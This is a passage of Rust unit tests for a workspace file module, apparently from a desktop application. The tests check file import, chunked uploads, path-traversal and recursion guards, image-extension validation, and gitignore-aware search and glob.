        fixture.workspace.unregister_ephemeral_root("wt:a");
        fixture.workspace.unregister_ephemeral_root("wt:b");
        fixture.workspace.remove_worktree("project", &wt_a).await.unwrap();
        fixture.workspace.remove_worktree("project", &wt_b).await.unwrap();
        assert!(!wt_a.exists(), "worktree A should be removed");
        assert!(!wt_b.exists(), "worktree B should be removed");
    }

    #[test]
    fn import_external_paths_copies_files_and_folders_and_guards_boundaries() {
        let fixture = fixture();
        let external = tempfile::tempdir().unwrap();
        let video = external.path().join("REKLAMA1.mp4");
        fs::write(&video, b"fake-video-payload-bytes").unwrap();

        let imported = fixture
            .workspace
            .import_external_paths(
                "project",
                "chat-attachments",
                &[video.to_string_lossy().into_owned()],
            )
            .unwrap();
        assert_eq!(imported.len(), 1);
        assert_eq!(imported[0].path, "chat-attachments/REKLAMA1.mp4");
        assert_eq!(imported[0].name, "REKLAMA1.mp4");
        assert_eq!(imported[0].size, 24);
        assert!(!imported[0].is_dir);
        assert_eq!(
            fs::read(fixture.root.join("chat-attachments/REKLAMA1.mp4")).unwrap(),
            b"fake-video-payload-bytes"
        );

        // Same-file canonical no-op guard: importing a file onto itself must not truncate it.
        let same_path = fixture
            .root
            .join("chat-attachments/REKLAMA1.mp4")
            .to_string_lossy()
            .into_owned();
        let same = fixture
            .workspace
            .import_external_paths("project", "chat-attachments", &[same_path])
            .unwrap();
        assert_eq!(same[0].size, 24);
        assert_eq!(
            fs::read(fixture.root.join("chat-attachments/REKLAMA1.mp4")).unwrap(),
            b"fake-video-payload-bytes"
        );

        // Recursive folder import skips `.git`.
        let bundle = external.path().join("media-pack");
        fs::create_dir_all(bundle.join("nested")).unwrap();
        fs::create_dir_all(bundle.join(".git")).unwrap();
        fs::write(bundle.join("nested/clip.txt"), b"hello").unwrap();
        fs::write(bundle.join(".git/HEAD"), b"ref: refs/heads/main").unwrap();
        let dir_res = fixture
            .workspace
            .import_external_paths("project", "", &[bundle.to_string_lossy().into_owned()])
            .unwrap();
        assert_eq!(dir_res.len(), 2);
        assert!(dir_res[0].is_dir);
        assert_eq!(dir_res[0].path, "media-pack");
        assert_eq!(dir_res[1].path, "media-pack/nested/clip.txt");
        assert_eq!(
            fs::read(fixture.root.join("media-pack/nested/clip.txt")).unwrap(),
            b"hello"
        );
        assert!(!fixture.root.join("media-pack/.git").exists());

        // Self-copy recursion guard: cannot copy a folder into its own descendant.
        let self_dir = fixture.root.join("media-pack").to_string_lossy().into_owned();
        let err = fixture
            .workspace
            .import_external_paths("project", "media-pack/nested", &[self_dir])
            .unwrap_err();
        assert!(err.to_string().contains("into itself"), "got: {err}");

        // Path traversal guard on target_dir.
        let err = fixture
            .workspace
            .import_external_paths(
                "project",
                "../escape",
                &[video.to_string_lossy().into_owned()],
            )
            .unwrap_err();
        assert!(err.to_string().contains("not allowed"), "got: {err}");
    }

    #[test]
    fn chunked_upload_assembles_overwrites_and_aborts_cleanly() {
        let fixture = fixture();
        let size1 = fixture
            .workspace
            .upload_write_chunk("project", "up1234", true, b"hello ")
            .unwrap();
        assert_eq!(size1, 6);
        let size2 = fixture
            .workspace
            .upload_write_chunk("project", "up1234", false, b"world!")
            .unwrap();
        assert_eq!(size2, 12);
        let final_size = fixture
            .workspace
            .upload_finish("project", "up1234", "clips/demo.bin")
            .unwrap();
        assert_eq!(final_size, 12);
        assert_eq!(
            fs::read(fixture.root.join("clips/demo.bin")).unwrap(),
            b"hello world!"
        );
        assert!(!fixture.root.join(".ajelix-upload-up1234.tmp").exists());

        // Overwrite existing target cleanly (Windows-safe rename).
        fixture
            .workspace
            .upload_write_chunk("project", "up5678", true, b"replaced")
            .unwrap();
        fixture
            .workspace
            .upload_finish("project", "up5678", "clips/demo.bin")
            .unwrap();
        assert_eq!(
            fs::read(fixture.root.join("clips/demo.bin")).unwrap(),
            b"replaced"
        );

        // Abort removes staging temp file.
        fixture
            .workspace
            .upload_write_chunk("project", "upabort", true, b"partial")
            .unwrap();
        assert!(fixture.root.join(".ajelix-upload-upabort.tmp").exists());
        fixture
            .workspace
            .upload_abort("project", "upabort")
            .unwrap();
        assert!(!fixture.root.join(".ajelix-upload-upabort.tmp").exists());

        // Reject invalid upload_id.
        let err = fixture
            .workspace
            .upload_write_chunk("project", "../bad", true, b"x")
            .unwrap_err();
        assert!(err.to_string().contains("invalid upload_id"), "got: {err}");
    }

    #[test]
    fn read_external_image_bytes_validates_extension() {
        let external = tempfile::tempdir().unwrap();
        let png = external.path().join("shot.png");
        fs::write(&png, b"\x89PNG\r\n\x1a\n").unwrap();
        let bytes = FileTree::read_external_image_bytes(&png.to_string_lossy()).unwrap();
        assert_eq!(bytes, b"\x89PNG\r\n\x1a\n");

        let mp4 = external.path().join("clip.mp4");
        fs::write(&mp4, b"video").unwrap();
        let err = FileTree::read_external_image_bytes(&mp4.to_string_lossy()).unwrap_err();
        assert!(err.to_string().contains("unsupported image extension"), "got: {err}");
    }

    #[test]
    fn search_and_glob_respect_gitignore_skip_vendor_and_binaries_and_support_scope_and_cancel() {
        let fixture = fixture();
        fixture.workspace.write("project", ".gitignore", "generated/\n*.log\n").unwrap();
        fixture.workspace.write("project", "src/CustomerEdit.vue", "<h1>Personas dati</h1>\n").unwrap();
        fixture.workspace.write("project", "other/Notes.txt", "Personas dati\n").unwrap();
        fixture.workspace.write("project", "generated/bundle.js", "Personas dati\n").unwrap();
        fixture.workspace.write("project", "app.log", "Personas dati\n").unwrap();
        fixture.workspace.write("project", "vendor/pkg/lib.php", "Personas dati\n").unwrap();
        fixture.workspace.write("project", "dist/app.js", "Personas dati\n").unwrap();
        fixture.workspace.write("project", "bin/Debug/out.txt", "Personas dati\n").unwrap();
        fixture.workspace.write_bytes("project", "assets/video.mp4", b"Personas dati").unwrap();
        fixture.workspace.write_bytes("project", "assets/blob.custom", b"abc\0Personas dati").unwrap();

        // Root search skips .gitignore, vendor/, dist/, bin/, .mp4, and NUL-byte binaries.
        let hits = fixture.workspace.search("project", "Personas dati", None).unwrap();
        let paths: Vec<&str> = hits.iter().map(|m| m.path.as_str()).collect();
        assert_eq!(paths, vec!["other/Notes.txt", "src/CustomerEdit.vue"]);

        // Subdirectory scoping narrows results cleanly.
        let scoped = fixture
            .workspace
            .search_scoped("project", "Personas dati", Some("src"), None, None)
            .unwrap();
        let scoped_paths: Vec<&str> = scoped.iter().map(|m| m.path.as_str()).collect();
        assert_eq!(scoped_paths, vec!["src/CustomerEdit.vue"]);

        // Single-file scoping works too.
        let single = fixture
            .workspace
            .search_scoped("project", "Personas dati", Some("src/CustomerEdit.vue"), None, None)
            .unwrap();
        assert_eq!(single.len(), 1);
        assert_eq!(single[0].line_number, 1);

        // Glob also respects .gitignore and vendor/dist/bin skipping.
        let globbed = fixture.workspace.glob("project", "*.js", None).unwrap();
        assert!(globbed.is_empty(), "ignored/dist .js files should be skipped: {globbed:?}");

        // Cancelled token exits immediately with empty results.
        let cancel = CancellationToken::new();
        cancel.cancel();
        let cancelled = fixture
            .workspace
            .search_scoped("project", "Personas dati", None, None, Some(&cancel))
            .unwrap();
        assert!(cancelled.is_empty());
    }
